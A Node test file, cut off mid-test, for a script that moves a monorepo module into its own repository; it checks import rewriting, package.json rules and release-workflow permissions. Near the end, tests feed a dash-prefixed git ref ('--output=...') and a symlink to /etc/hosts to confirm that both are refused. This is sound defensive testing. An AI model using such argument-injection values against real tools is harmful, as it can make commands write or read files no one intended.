// node --test scripts/move-module.test.mjs
// Each test that needs a main checkout builds a small one in a scratch folder.

import assert from 'node:assert/strict';
import { execFileSync, spawn, spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { fileURLToPath, pathToFileURL } from 'node:url';
import zlib from 'node:zlib';
import { createRequire } from 'node:module';
import { brokenText, checkInstalled as auditCheck, checkShrinkwrapPackages, checkTree, readOverrides } from './audit-overrides.mjs';
import { packedManifestOf, problemsWith } from './judge-packed.mjs';
import { parseWorkflow } from './workflow-yaml.mjs';
import { entriesOfFolder, rawTarball } from './fixtures/npm-form-tar.mjs';
import { bareInstallBeside, differences, filesIn, hiddenInstallScripts, placedManifest, isEngines, isHostName, isRegistryRange, lfNodeOf, listedCounts, listedEntries, maySet, optionalLeftOut, startProblems, outsideRangeCause, packFileName, packagesOnDisk, pinnedTree, placedFilesDiffer, stagingFiles } from './install-matches-shrinkwrap.mjs';
import { checkShrinkwrap, makeShrinkwrap, readFullLock } from './make-shrinkwrap.mjs';
import { checkInstalled, checkPacked, decide, loadSemver, overrideKeys, parseMissing, pinSaid, readLock, Refusal as PinRefusal } from './offline-pins.mjs';
import { closureOf, overriddenName, overridesInClosure, parseLock } from './closure-overrides.mjs';
import { bundledFiles, cratesOf, noticeText, packagesOf, readLicenses } from './write-notice.mjs';
import { actionsNotPinned, addCommand, ALLOWED_TEXT, KIT_DATABASE, checkResult, codeStrings, installSection, KEYWORDS_BEFORE_A_REGEX, listNamesFor, moveModule, nodeReachesFor, nodeReachesSentence, npmOverrideFor, installScriptsFor, installScriptsSentence, Refusal, refuseOwnInstallScripts, refuseScriptsThatLeave, refuseTaggedActions, render, rewritePackage, rewriteSource, SOURCE_EXTENSIONS, refuseUnnamedWorkflowChanges, releaseWorkflowWithCargoTest, workflowWithDatabase, workflowWithRustToolchain } from './move-module.mjs';

Object.assign(process.env, {
  GIT_AUTHOR_NAME: 'Test',
  GIT_AUTHOR_EMAIL: 'test@example.com',
  GIT_COMMITTER_NAME: 'Test',
  GIT_COMMITTER_EMAIL: 'test@example.com',
  GIT_CONFIG_GLOBAL: '/dev/null',
  GIT_CONFIG_SYSTEM: '/dev/null',
  // macOS's tar would add an AppleDouble entry (._name) beside each file, which no npm pack writes and listen-fire add refuses.
  COPYFILE_DISABLE: '1',
});

const here = path.dirname(fileURLToPath(import.meta.url));
const git = (cwd, ...args) => execFileSync('git', ['-C', cwd, ...args], { encoding: 'utf8' });
const scratch = () => fs.mkdtempSync(path.join(os.tmpdir(), 'move-module-test-'));
const put = (root, file, content) => {
  fs.mkdirSync(path.dirname(path.join(root, file)), { recursive: true });
  fs.writeFileSync(path.join(root, file), content);
};
const refusal = (fn, pattern) => assert.throws(fn, (error) => error instanceof Refusal && pattern.test(error.message), `expected a refusal matching ${pattern}`);
const quiet = () => {};

const MODULE_PACKAGE = {
  name: '@listen-fire/foo',
  license: 'Apache-2.0',
  version: '1.2.3',
  description: 'Foo.',
  scripts: {
    'code:type-check': 'tsc --pretty --noEmit && node ../../scripts/check-module-boundary.cjs',
    test: 'jest --config jest.config.cjs',
    'build:component': 'lf-build-component',
    bench: 'tsx bench/run.ts',
    prepack: 'node ../../scripts/build-packages.cjs .',
    postpack: 'node ../../scripts/build-packages.cjs --restore .',
  },
  lf: { name: '@lf/foo', component: 'dist/foo.wasm', reaches: ['api.foo.example', 'files.foo.example'], kit: { fake: ['node', '__test__/serve_fake.cjs'] } },
  dependencies: { '@listen-fire/module-kit': 'workspace:^', zod: '4.6.7' },
  peerDependencies: { '@listen-fire/engine': '>=0.17.1 <1.0.0' },
  devDependencies: {
    '@listen-fire/engine': 'workspace:^',
    'module-kit': 'workspace:@listen-fire/module-kit@*',
    'movement-engine': 'workspace:@listen-fire/engine@*',
    typescript: '5.5.4',
  },
  repository: { type: 'git', url: 'https://github.com/listen-fire/listen-fire.git', directory: 'modules/foo' },
};

const ADAPTER_SOURCE = `import { BaseAdapter } from 'module-kit/adapter/base';
import type { Thing } from "movement-engine/public/adapter";
import { x } from 'engine-contracts';
import { lang } from 'movement-lang';
import { section } from 'handbook/testing';
import { other } from './local';
// import { commented } from 'module-kit'; and a word: module-kit
const text = 'from module-kit and require("module-kit")';
const message = \`import 'module-kit' is only text, and \${await import('module-kit/define')}\`;
const lazy = () => import('module-kit/lazy');
const loaded = require('engine-contracts/plugin_spec');
jest.mock('module-kit/log', () => ({}));
const where = require.resolve('movement-lang/bin');
describe('module-kit', () => it('names module-kit', () => {}));
export * from 'module-kit/exports';
`;

// The move's own second check refuses the decoys in ADAPTER_SOURCE (quoted names that are only text), so a real move gets a source without them.
const MOVED_ADAPTER_SOURCE = `import { BaseAdapter } from 'module-kit/adapter/base';\nimport { other } from './local';\nexport * from 'module-kit/exports';\n`;

function makeMainCheckout() {
  const main = scratch();
  git(main, 'init', '--quiet', '--initial-branch=main');
  put(main, 'packages/module-kit/package.json', JSON.stringify({ name: '@listen-fire/module-kit', version: '0.17.0' }));
  put(main, 'packages/movement-engine/package.json', JSON.stringify({ name: '@listen-fire/engine', version: '0.18.0' }));
  put(main, 'modules/foo/package.json', `${JSON.stringify(MODULE_PACKAGE, null, 2)}\n`);
  put(main, 'modules/foo/adapter.ts', MOVED_ADAPTER_SOURCE);
  put(main, 'modules/foo/index.ts', "export const a = 1;\n");
  put(main, 'modules/foo/__test__/serve_fake.cjs', "console.log('fake');\n");
  put(main, 'modules/foo/__test__/adapter.unit.test.ts', "import { it } from 'module-kit';\n");
  put(main, 'modules/foo/kit-writes/create.mvt', 'write\n');
  put(main, 'modules/foo/jest.config.cjs', "module.exports = require('../../jest.config.base.cjs')(__dirname);\n");
  put(main, 'modules/foo/bench/run.ts', "import 'module-kit';\n");
  put(main, 'modules/foo/CHANGELOG.md', '# foo\n');
  put(main, 'modules/bar/package.json', JSON.stringify({ name: '@listen-fire/bar', version: '1.0.0' }));
  git(main, 'add', '.');
  git(main, 'commit', '--quiet', '-m', 'first');
  const first = git(main, 'rev-parse', 'HEAD').trim();
  put(main, 'modules/foo/index.ts', 'export const a = 2;\n');
  put(main, 'packages/module-kit/package.json', JSON.stringify({ name: '@listen-fire/module-kit', version: '0.19.0' }));
  git(main, 'add', '.');
  git(main, 'commit', '--quiet', '-m', 'second');
  // Untracked and half written files that must not come along.
  put(main, 'modules/foo/node_modules/dep/index.js', 'x');
  put(main, 'modules/foo/dist/foo.wasm', 'x');
  put(main, 'modules/foo/kit-report.json', '{}');
  put(main, 'modules/foo/half_written.ts', 'import {');
  return { main, first, second: git(main, 'rev-parse', 'HEAD').trim() };
}

// A release workflow with the jobs named, each a job of one step: the shape the move reads the template's publish.yml for.
const RIGHTS_OF_RELEASE_JOBS = { 'push-component': ['contents: read', 'packages: write'], publish: ['contents: read', 'id-token: write'] };
const BUILD_STEP_OF_RELEASE_JOB = { test: 'Install (only the install scripts pnpm.onlyBuiltDependencies names run), type-check, unit tests', verify: 'Check, build and pack, from this checkout' };
// The two steps as the real template writes them: the move rewrites the first for a Rust module and writes a limiter's database into the second.
const BUILD_STEP_TEXT = {
  test: `      - name: ${BUILD_STEP_OF_RELEASE_JOB.test}\n        run: |\n          folder="modules/\${GITHUB_REF_NAME%-v*}"\n          corepack pnpm install --frozen-lockfile\n          cd "$folder"\n          corepack pnpm code:type-check\n          corepack pnpm test -- --maxWorkers=2\n`,
  verify: `      - name: ${BUILD_STEP_OF_RELEASE_JOB.verify}\n        env:\n          FOLDER: \${{ steps.module.outputs.folder }}\n        run: scripts/check-module.sh "$FOLDER"\n`,
};
// `rights` replaces the permissions of the jobs it names (a list of lines, or null for no block).
const releaseWorkflowOf = (jobs, rights = {}) => `name: publish\n# The packages it names: none.\non:\n  push:\n    tags:\n      - "*-v*"\njobs:\n${jobs.map((job) => {
  const lines = job in rights ? rights[job] : (RIGHTS_OF_RELEASE_JOBS[job] ?? ['contents: read']);
  // The step the real template builds in, which the move writes a Rust module's toolchain step before.
  const step = job in BUILD_STEP_OF_RELEASE_JOB ? BUILD_STEP_TEXT[job] : `      - run: echo ${job}\n`;
  return `  ${job}:\n    runs-on: ubuntu-latest\n${lines === null ? '' : `    permissions:\n${lines.map((line) => `      ${line}\n`).join('')}`}    steps:\n${step}`;
}).join('')}`;

// The shape of the real template's check job, where the move writes a limiter's database: a service before steps, the address beside FOLDER.
const CHECK_WITH_FOLDER = 'name: check\non: [pull_request]\njobs:\n  check:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n\n    steps:\n      - name: Check ${{ matrix.folder }}\n        env:\n          FOLDER: ${{ matrix.folder }}\n        run: scripts/check-module.sh "$FOLDER"\n';

function makeTemplate({ publishWorkflow = null, checkWorkflow = 'name: check\non: [pull_request]\njobs:\n  check:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n      - run: echo check\n' } = {}) {
  const template = scratch();
  git(template, 'init', '--quiet', '--initial-branch=main');
  for (const file of ['.nvmrc', '.gitignore', 'jest.config.base.cjs', 'pnpm-workspace.yaml', 'LICENSE', 'NOTICE']) put(template, file, file === '.gitignore' ? 'scratch/\n' : `${file}\n`);
  // A workflow the move reads as YAML, for its actions.
  put(template, '.github/workflows/check.yml', checkWorkflow);
  put(template, '.github/workflows/publish.yml', publishWorkflow ?? releaseWorkflowOf(['test', 'verify', 'judge', 'push-component', 'publish']));
  put(template, 'package.json', `${JSON.stringify({ name: 'listen-fire-modules', private: true, scripts: { check: 'scripts/check-module.sh', release: 'scripts/publish-module.sh' } }, null, 2)}\n`);
  put(template, 'programs.json', `${JSON.stringify({ newest: '<release>', tooling: '<release>', minors: { 0: '0.12.0' } }, null, 2)}\n`);
  put(template, 'scripts/check-module.sh', '#!/bin/sh\n');
  fs.chmodSync(path.join(template, 'scripts/check-module.sh'), 0o755);
  put(template, 'scripts/move-module.mjs', 'not copied\n');
  put(template, 'scripts/templates/README.md', fs.readFileSync(path.join(here, 'templates/README.md')));
  put(template, 'scripts/templates/CONTRIBUTING.md', fs.readFileSync(path.join(here, 'templates/CONTRIBUTING.md')));
  put(template, 'modules/airtable/package.json', `${JSON.stringify({ name: '@listen-fire/airtable', files: ['dist'], publishConfig: { access: 'public' } }, null, 2)}\n`);
  for (const file of ['tsconfig.json', 'tsconfig.build.json', 'jest.config.cjs']) put(template, `modules/airtable/${file}`, `template ${file}\n`);
  git(template, 'add', '.');
  git(template, 'commit', '--quiet', '-m', 'template');
  return template;
}

const options = (fixture, template, target, extra = {}) => ({ module: 'foo', from: fixture.main, ref: fixture.first, target, template, ...extra });

test('the release workflow of a module with a component says, on its one line for it, the packages whose install scripts run: slack\'s one, or none; a template without that line is refused', () => {
  const fixture = makeMainCheckout();
  const headerOf = (target) => fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8').split('\n').filter((line) => line.startsWith('# The packages it names: '));
  const slack = installScriptsFor('slack', {});
  const named = path.join(scratch(), 'named');
  moveModule(options(fixture, makeTemplate(), named, { installScriptsTable: { foo: slack } }), quiet);
  assert.deepEqual(headerOf(named), [`# The packages it names: better-sqlite3 (${slack['better-sqlite3']}).`]);
  const none = path.join(scratch(), 'none');
  moveModule(options(fixture, makeTemplate(), none, { installScriptsTable: {} }), quiet);
  assert.deepEqual(headerOf(none), ['# The packages it names: none.']);
  const template = makeTemplate();
  put(template, '.github/workflows/publish.yml', releaseWorkflowOf(['test', 'verify', 'judge', 'push-component', 'publish']).replace('# The packages it names: none.\n', ''));
  git(template, 'commit', '--quiet', '-am', 'no line');
  refusal(() => moveModule(options(fixture, template, path.join(scratch(), 'out')), quiet), /has 0 lines that begin "# The packages it names: "/);
});

test('the move refuses a template whose release workflow lacks the jobs verify, judge, push-component and publish, read as YAML: it would give the release before the split', () => {
  const fixture = makeMainCheckout();
  for (const [jobs, said] of [
    [['check', 'publish'], /has no job verify, judge, push-component \(its jobs: check, publish\)/],
    [['test', 'verify', 'push-component', 'publish'], /has no job judge \(its jobs: test, verify, push-component, publish\)/],
  ]) {
    const template = makeTemplate();
    put(template, '.github/workflows/publish.yml', releaseWorkflowOf(jobs));
    git(template, 'commit', '--quiet', '-am', 'the old release');
    const target = path.join(scratch(), 'out');
    refusal(() => moveModule(options(fixture, template, target), quiet), said);
    refusal(() => moveModule(options(fixture, template, target), quiet), /The template must carry the release workflow patch/);
    assert.ok(!fs.existsSync(target), 'nothing was written');
  }
  // A text search would take a job name in a comment or a step; the workflow is read as YAML.
  const template = makeTemplate();
  put(template, '.github/workflows/publish.yml', `# jobs: verify, judge, push-component, publish\n${releaseWorkflowOf(['check', 'publish']).replace('echo check', 'echo judge push-component verify')}`);
  git(template, 'commit', '--quiet', '-am', 'names in text only');
  refusal(() => moveModule(options(fixture, template, path.join(scratch(), 'out')), quiet), /has no job verify, judge, push-component/);
  put(template, '.github/workflows/publish.yml', 'jobs:\n  verify: >\n    folded\n');
  git(template, 'commit', '--quiet', '-am', 'not the subset');
  refusal(() => moveModule(options(fixture, template, path.join(scratch(), 'out')), quiet), /cannot be read as a workflow/);
});
test('the move refuses a template whose release workflow gives a job rights that are not its own: only publish holds id-token: write, only push-component holds packages: write, every other job contents: read', () => {
  const fixture = makeMainCheckout();
  const all = ['test', 'verify', 'judge', 'push-component', 'publish'];
  for (const [rights, said] of [
    [{ publish: ['contents: read', 'id-token: write', 'packages: write'] }, /gives the job publish the permissions \{"contents":"read","id-token":"write","packages":"write"\}; it must hold \{"contents":"read","id-token":"write"\} and nothing more/],
    [{ judge: ['contents: read', 'id-token: write'] }, /gives the job judge the permissions \{"contents":"read","id-token":"write"\}; it must hold \{"contents":"read"\} and nothing more/],
    [{ verify: ['contents: write'] }, /gives the job verify the permissions \{"contents":"write"\}; it must hold \{"contents":"read"\}/],
    [{ test: ['contents: read', 'packages: write'] }, /gives the job test the permissions \{"contents":"read","packages":"write"\}; it must hold \{"contents":"read"\}/],
    [{ 'push-component': ['contents: read'] }, /gives the job push-component the permissions \{"contents":"read"\}; it must hold \{"contents":"read","packages":"write"\}/],
    [{ 'push-component': ['contents: read', 'packages: write', 'id-token: write'] }, /gives the job push-component the permissions .*"id-token":"write"/],
    [{ judge: null }, /gives the job judge no permissions block; it must hold \{"contents":"read"\}/],
  ]) {
    const template = makeTemplate();
    put(template, '.github/workflows/publish.yml', releaseWorkflowOf(all, rights));
    git(template, 'commit', '--quiet', '-am', 'rights');
    const target = path.join(scratch(), 'out');
    refusal(() => moveModule(options(fixture, template, target), quiet), said);
    refusal(() => moveModule(options(fixture, template, target), quiet), /The template must carry the release workflow patch/);
    assert.ok(!fs.existsSync(target), 'nothing was written');
  }
  const good = makeTemplate();
  moveModule(options(fixture, good, path.join(scratch(), 'fine')), quiet);
});
const filesOf = (root) => {
  const found = [];
  const walk = (dir) => {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      if (entry.name === '.git') continue;
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) walk(full);
      else found.push(path.relative(root, full));
    }
  };
  walk(root);
  return found.sort();
};

// ---- the import rewrites ----------------------------------------------------

test('import specifiers become the published names, in every form a specifier takes', () => {
  const out = rewriteSource(ADAPTER_SOURCE, { file: 'modules/foo/adapter.ts', moduleDir: 'modules/foo' });
  for (const line of [
    "import { BaseAdapter } from '@listen-fire/module-kit/adapter/base';",
    'import type { Thing } from "@listen-fire/engine/public/adapter";',
    "import { x } from '@listen-fire/engine-contracts';",
    "import { lang } from '@listen-fire/movement-lang';",
    "import { section } from '@listen-fire/handbook/testing';",
    "import { other } from './local';",
    "const lazy = () => import('@listen-fire/module-kit/lazy');",
    "const loaded = require('@listen-fire/engine-contracts/plugin_spec');",
    "jest.mock('@listen-fire/module-kit/log', () => ({}));",
    "const where = require.resolve('@listen-fire/movement-lang/bin');",
    "export * from '@listen-fire/module-kit/exports';",
  ]) assert.ok(out.includes(line), `missing: ${line}`);
  assert.ok(out.includes('${await import(\'@listen-fire/module-kit/define\')}'), 'a specifier inside a template expression is code');
});

test('a matching word in a comment or in a string that is not a specifier stays as it is', () => {
  const out = rewriteSource(ADAPTER_SOURCE, { file: 'modules/foo/adapter.ts', moduleDir: 'modules/foo' });
  for (const line of [
    "// import { commented } from 'module-kit'; and a word: module-kit",
    `const text = 'from module-kit and require("module-kit")';`,
    "const message = `import 'module-kit' is only text, and ",
    "describe('module-kit', () => it('names module-kit', () => {}));",
  ]) assert.ok(out.includes(line), `changed: ${line}`);
});

test('a regular expression with a quote in it does not confuse the scan', () => {
  const source = "const re = /'module-kit/g;\nimport { a } from 'module-kit';\n";
  assert.equal(rewriteSource(source, { file: 'modules/foo/a.ts', moduleDir: 'modules/foo' }), "const re = /'module-kit/g;\nimport { a } from '@listen-fire/module-kit';\n");
  assert.equal(codeStrings("a /* 'x' */ 'y' // 'z'\n").length, 1);
});

test('a path that leaves the folder is replaced by a package resolution', () => {
  const source = "const serve = join(__dirname, '../../../packages/module-kit/bin/serve-module.cjs');\n";
  assert.equal(
    rewriteSource(source, { file: 'modules/foo/__test__/a.unit.test.ts', moduleDir: 'modules/foo' }),
    "const serve = require.resolve('@listen-fire/module-kit/bin/serve-module.cjs');\n",
  );
});

test('the fake channels binary a test starts is a package resolution too', () => {
  assert.equal(
    rewriteSource("const FAKE = join(__dirname, '../../../packages/fake-channels/bin/fake-channels.cjs');\n", { file: 'modules/foo/__test__/a.unit.test.ts', moduleDir: 'modules/foo' }),
    "const FAKE = require.resolve('@listen-fire/fake-channels/bin/fake-channels.cjs');\n",
  );
});

test('an import that leaves the folder with no rewrite rule is refused, naming the file and line', () => {
  refusal(() => rewriteSource("\n\nimport { x } from '../../other/thing';\n", { file: 'modules/foo/a.ts', moduleDir: 'modules/foo' }), /modules\/foo\/a\.ts line 3 .*'\.\.\/\.\.\/other\/thing'.*no rewrite/);
  refusal(() => rewriteSource("const p = join(__dirname, '../../../docs/x.md');\n", { file: 'modules/foo/__test__/a.ts', moduleDir: 'modules/foo' }), /line 1 .*docs\/x\.md/);
});

test('a path to a file the new repository also has at its root is allowed', () => {
  const source = "module.exports = require('../../jest.config.base.cjs')(__dirname);\n";
  assert.equal(rewriteSource(source, { file: 'modules/foo/jest.config.cjs', moduleDir: 'modules/foo' }), source);
});

test('a name that exists only inside the main repository, with no rule, is refused', () => {
  refusal(() => rewriteSource("import x from 'movement-engine/private/y';\n", { file: 'modules/foo/a.ts', moduleDir: 'modules/foo' }), /line 1 .*'movement-engine\/private\/y'/);
  refusal(() => rewriteSource("import x from 'my-alias/y';\n", { file: 'modules/foo/a.ts', moduleDir: 'modules/foo', extraAliasHeads: new Set(['my-alias']) }), /'my-alias\/y'/);
});

// ---- the package.json rules -------------------------------------------------

const versions = new Map([['@listen-fire/module-kit', '0.17.0'], ['@listen-fire/engine', '0.18.0']]);
const templatePkg = { files: ['dist'], publishConfig: { access: 'public' } };
const rewrite = (pkg, extra = {}) => rewritePackage(pkg, { versions, templatePkg, repository: 'https://github.com/listen-fire/foo.git', moduleName: 'foo', ...extra });

test('workspace ranges become the caret of the version at the commit, and aliases and packing scripts go', () => {
  const { pkg, aliasNames } = rewrite(MODULE_PACKAGE);
  assert.equal(pkg.dependencies['@listen-fire/module-kit'], '^0.17.0');
  assert.equal(pkg.dependencies.zod, '4.6.7');
  assert.equal(pkg.devDependencies['@listen-fire/engine'], '^0.18.0');
  assert.deepEqual(Object.keys(pkg.devDependencies), ['@listen-fire/engine', 'typescript']);
  assert.deepEqual([...aliasNames].sort(), ['module-kit', 'movement-engine']);
  assert.deepEqual(Object.keys(pkg.scripts), ['code:type-check', 'test', 'build:npm', 'build:component']);
  assert.equal(pkg.scripts['code:type-check'], 'tsc --pretty --noEmit');
  assert.equal(pkg.scripts['build:npm'], 'node ../../scripts/build-npm-package.mjs .');
  assert.deepEqual(pkg.peerDependencies, MODULE_PACKAGE.peerDependencies);
  assert.deepEqual(pkg.repository, { type: 'git', url: 'https://github.com/listen-fire/foo.git', directory: 'modules/foo' });
  assert.deepEqual(pkg.publishConfig, { access: 'public' });
  assert.ok(!('publishTo' in pkg));
});

test('the module\'s own files list is kept, not the template\'s', () => {
  const { pkg } = rewrite({ ...MODULE_PACKAGE, files: ['dist', 'CHANGELOG.md'] });
  assert.deepEqual(pkg.files, ['dist', 'CHANGELOG.md']);
});

test('a dependency on an internal name with a plain range is refused, naming the published package', () => {
  refusal(() => rewrite({ ...MODULE_PACKAGE, dependencies: { 'module-kit': '^1' } }), /dependencies\.module-kit is '\^1'.*@listen-fire\/module-kit/);
  refusal(() => rewrite({ ...MODULE_PACKAGE, devDependencies: { 'movement-engine': '1.0.0' } }), /devDependencies\.movement-engine is '1\.0\.0'.*@listen-fire\/engine/);
});

test('publishTo is written, after version, only when it is given', () => {
  const { pkg } = rewrite(MODULE_PACKAGE, { publishTo: 'ghcr.io/x/foo' });
  assert.deepEqual(Object.keys(pkg).slice(0, 4), ['name', 'license', 'version', 'publishTo']);
});

test('a workspace dependency that has no rule or no package is refused', () => {
  refusal(() => rewrite({ ...MODULE_PACKAGE, dependencies: { '@listen-fire/nope': 'workspace:^' } }), /dependencies\.@listen-fire\/nope .*no package named/);
  refusal(() => rewrite({ ...MODULE_PACKAGE, dependencies: { '@listen-fire/engine': 'workspace:^1.0.0' } }), /dependencies\.@listen-fire\/engine is 'workspace:\^1\.0\.0'/);
});

// ---- the templates ----------------------------------------------------------

test('a template block is kept or dropped by its key, and a missing value is refused', () => {
  const template = 'a\n{{#if x}}\nyes {{n}}\n{{/if}}\n{{#unless x}}\nno\n{{/unless}}\nb{{#if x}} inline{{/if}}\n';
  assert.equal(render(template, { x: true, n: 1 }), 'a\nyes 1\nb inline\n');
  assert.equal(render(template, { x: '', n: 1 }), 'a\nno\nb\n');
  refusal(() => render('{{missing}}', {}), /\{\{missing\}\}/);
});

// ---- the move ---------------------------------------------------------------

// A moved repository's scripts come from the folder beside the script, not from the template.
const scriptsBesideTheScript = fs.readdirSync(here, { withFileTypes: true })
  .filter((entry) => entry.isFile() && !/^move-module(\.test)?\.mjs$/.test(entry.name))
  .map((entry) => `scripts/${entry.name}`)
  .sort();

test('the move writes the recipe\'s folder, from the commit, with one commit and no remote', () => {
  const fixture = makeMainCheckout();
  const template = makeTemplate();
  const target = path.join(scratch(), 'out');
  moveModule(options(fixture, template, target), quiet);

  assert.deepEqual(filesOf(target), [
    '.github/workflows/check.yml',
    '.github/workflows/publish.yml',
    '.gitignore',
    '.nvmrc',
    'CONTRIBUTING.md',
    'LICENSE',
    'README.md',
    'audit-overrides.json',
    'jest.config.base.cjs',
    'modules/foo/CHANGELOG.md',
    'modules/foo/__test__/adapter.unit.test.ts',
    'modules/foo/__test__/serve_fake.cjs',
    'modules/foo/adapter.ts',
    'modules/foo/index.ts',
    'modules/foo/jest.config.cjs',
    'modules/foo/kit-writes/create.mvt',
    'modules/foo/package.json',
    'modules/foo/tsconfig.build.json',
    'modules/foo/tsconfig.json',
    'package.json',
    'pnpm-workspace.yaml',
    'programs.json',
    ...scriptsBesideTheScript,
  ]);
  // Read at the first commit, not the working files and not the second commit.
  assert.equal(fs.readFileSync(path.join(target, 'modules/foo/index.ts'), 'utf8'), 'export const a = 1;\n');
  const pkg = JSON.parse(fs.readFileSync(path.join(target, 'modules/foo/package.json'), 'utf8'));
  assert.equal(pkg.dependencies['@listen-fire/module-kit'], '^0.17.0');
  assert.equal(fs.readFileSync(path.join(target, 'modules/foo/__test__/adapter.unit.test.ts'), 'utf8'), "import { it } from '@listen-fire/module-kit';\n");
  assert.equal(fs.readFileSync(path.join(target, 'modules/foo/tsconfig.json'), 'utf8'), 'template tsconfig.json\n');
  assert.equal(JSON.parse(fs.readFileSync(path.join(target, 'package.json'), 'utf8')).name, 'listen-fire-module-foo');
  assert.ok(fs.statSync(path.join(target, 'scripts/check-module.sh')).mode & 0o100, 'an executable script stays executable');

  assert.equal(git(target, 'rev-list', '--count', 'HEAD').trim(), '1');
  assert.equal(git(target, 'remote').trim(), '');
  assert.equal(git(target, 'status', '--short').trim(), '');
  const message = git(target, 'log', '-1', '--format=%B');
  assert.ok(message.includes(fixture.first), 'the commit message names the main commit');
  assert.ok(!message.includes(fixture.second));
});

test('publishTo and the release are written only when asked for, and NOTICE never', () => {
  const fixture = makeMainCheckout();
  const template = makeTemplate();
  const bare = path.join(scratch(), 'bare');
  const said = [];
  moveModule(options(fixture, template, bare), (line) => said.push(line));
  assert.ok(!('publishTo' in JSON.parse(fs.readFileSync(path.join(bare, 'modules/foo/package.json'), 'utf8'))));
  assert.ok(!fs.existsSync(path.join(bare, 'NOTICE')));
  assert.equal(JSON.parse(fs.readFileSync(path.join(bare, 'programs.json'), 'utf8')).newest, '<release>');
  assert.ok(said.some((line) => /publishTo is not set/.test(line)));
  assert.ok(said.some((line) => /NOTICE is made by scripts\/write-notice\.mjs/.test(line)));
  assert.ok(!/add ghcr\.io/.test(fs.readFileSync(path.join(bare, 'README.md'), 'utf8')), 'no address in the pages when none was given');

  const full = path.join(scratch(), 'full');
  moveModule(options(fixture, template, full, { 'publish-to': 'ghcr.io/x/modules/foo', release: '0.18.0' }), quiet);
  assert.equal(JSON.parse(fs.readFileSync(path.join(full, 'modules/foo/package.json'), 'utf8')).publishTo, 'ghcr.io/x/modules/foo');
  assert.ok(!fs.existsSync(path.join(full, 'NOTICE')), 'the template\'s list of another repository\'s packages is not copied');
  const programs = JSON.parse(fs.readFileSync(path.join(full, 'programs.json'), 'utf8'));
  assert.deepEqual([programs.newest, programs.tooling], ['0.18.0', '0.18.0']);
  assert.ok(fs.readFileSync(path.join(full, 'README.md'), 'utf8').includes('listen-fire add ghcr.io/x/modules/foo@1.2.3'));
});

test('the pages name the module and its hosts, and make no claim of safety', () => {
  const fixture = makeMainCheckout();
  const target = path.join(scratch(), 'out');
  moveModule(options(fixture, makeTemplate(), target, { title: 'Foo', 'publish-to': 'ghcr.io/x/foo' }), quiet);
  const readme = fs.readFileSync(path.join(target, 'README.md'), 'utf8');
  assert.ok(readme.includes('listen-fire add @lf/foo'));
  assert.ok(readme.includes('`api.foo.example`, `files.foo.example`'));
  const contributing = fs.readFileSync(path.join(target, 'CONTRIBUTING.md'), 'utf8');
  assert.ok(contributing.includes('`__test__/serve_fake.cjs`, a fake Foo'));
  assert.ok(contributing.includes('`kit-writes/`'));
  assert.ok(!contributing.includes('`kit-calls/`'));
  assert.ok(contributing.includes('such as `foo-v1.2.4`'));
  for (const text of [readme, contributing]) {
    assert.ok(!/\b(secure|securely|safe|safely|isolated|protected)\b/i.test(text));
    assert.ok(!/Airtable|\{\{/.test(text));
  }
});

test('a second run on the same inputs gives the same files, byte for byte', () => {
  const fixture = makeMainCheckout();
  const template = makeTemplate();
  const one = path.join(scratch(), 'one');
  const two = path.join(scratch(), 'two');
  moveModule(options(fixture, template, one, { 'publish-to': 'ghcr.io/x/foo' }), quiet);
  moveModule(options(fixture, template, two, { 'publish-to': 'ghcr.io/x/foo' }), quiet);
  assert.deepEqual(filesOf(one), filesOf(two));
  for (const file of filesOf(one)) assert.ok(fs.readFileSync(path.join(one, file)).equals(fs.readFileSync(path.join(two, file))), file);
});

test('an existing empty target is used; one that is not empty is refused and left alone', () => {
  const fixture = makeMainCheckout();
  const template = makeTemplate();
  const empty = scratch();
  moveModule(options(fixture, template, empty), quiet);
  assert.ok(fs.existsSync(path.join(empty, 'package.json')));
  const full = scratch();
  put(full, 'keep.txt', 'mine');
  refusal(() => moveModule(options(fixture, template, full), quiet), /exists and is not empty/);
  assert.deepEqual(fs.readdirSync(full), ['keep.txt']);
});

test('a module that is not a folder at that commit, and a commit that does not resolve, are refused', () => {
  const fixture = makeMainCheckout();
  const template = makeTemplate();
  refusal(() => moveModule(options(fixture, template, path.join(scratch(), 'o'), { module: 'nope' }), quiet), /no folder modules\/nope or role-modules\/nope at commit/);
  refusal(() => moveModule(options(fixture, template, path.join(scratch(), 'o'), { ref: 'deadbeef0000' }), quiet), /--ref deadbeef0000 is not a commit/);
  refusal(() => moveModule(options(fixture, template, path.join(scratch(), 'o'), { from: scratch() }), quiet), /is not a git checkout/);
});

test('a module whose package.json has no lf block is refused', () => {
  const fixture = makeMainCheckout();
  refusal(() => moveModule(options(fixture, makeTemplate(), path.join(scratch(), 'o'), { module: 'bar' }), quiet), /no "lf" block/);
});

test('an import that leaves the folder is refused with its file and line, and nothing is written', () => {
  const fixture = makeMainCheckout();
  put(fixture.main, 'modules/foo/leaky.ts', "export {};\nimport { y } from '../../other';\n");
  git(fixture.main, 'add', 'modules/foo/leaky.ts');
  git(fixture.main, 'commit', '--quiet', '-m', 'leaky');
  const target = path.join(scratch(), 'out');
  refusal(() => moveModule(options(fixture, makeTemplate(), target, { ref: 'HEAD' }), quiet), /modules\/foo\/leaky\.ts line 2 .*'\.\.\/\.\.\/other'/);
  assert.ok(!fs.existsSync(target));
});

// ---- the review's points ----------------------------------------------------

test('a --ref that begins with a dash is refused before git can read it as an option', () => {
  const fixture = makeMainCheckout();
  const target = path.join(scratch(), 'o');
  refusal(() => moveModule(options(fixture, makeTemplate(), target, { ref: '--output=/tmp/should-not-exist' }), quiet), /--ref --output=.* begins with "-"/);
  refusal(() => moveModule(options(fixture, makeTemplate(), target, { ref: '-q' }), quiet), /begins with "-"/);
  assert.ok(!fs.existsSync(target));
});

test('a symlink in the module\'s folder is refused and nothing is written', () => {
  const fixture = makeMainCheckout();
  fs.symlinkSync('/etc/hosts', path.join(fixture.main, 'modules/foo/link.txt'));
  git(fixture.main, 'add', 'modules/foo/link.txt');
  git(fixture.main, 'commit', '--quiet', '-m', 'link');
  const target = path.join(scratch(), 'out');
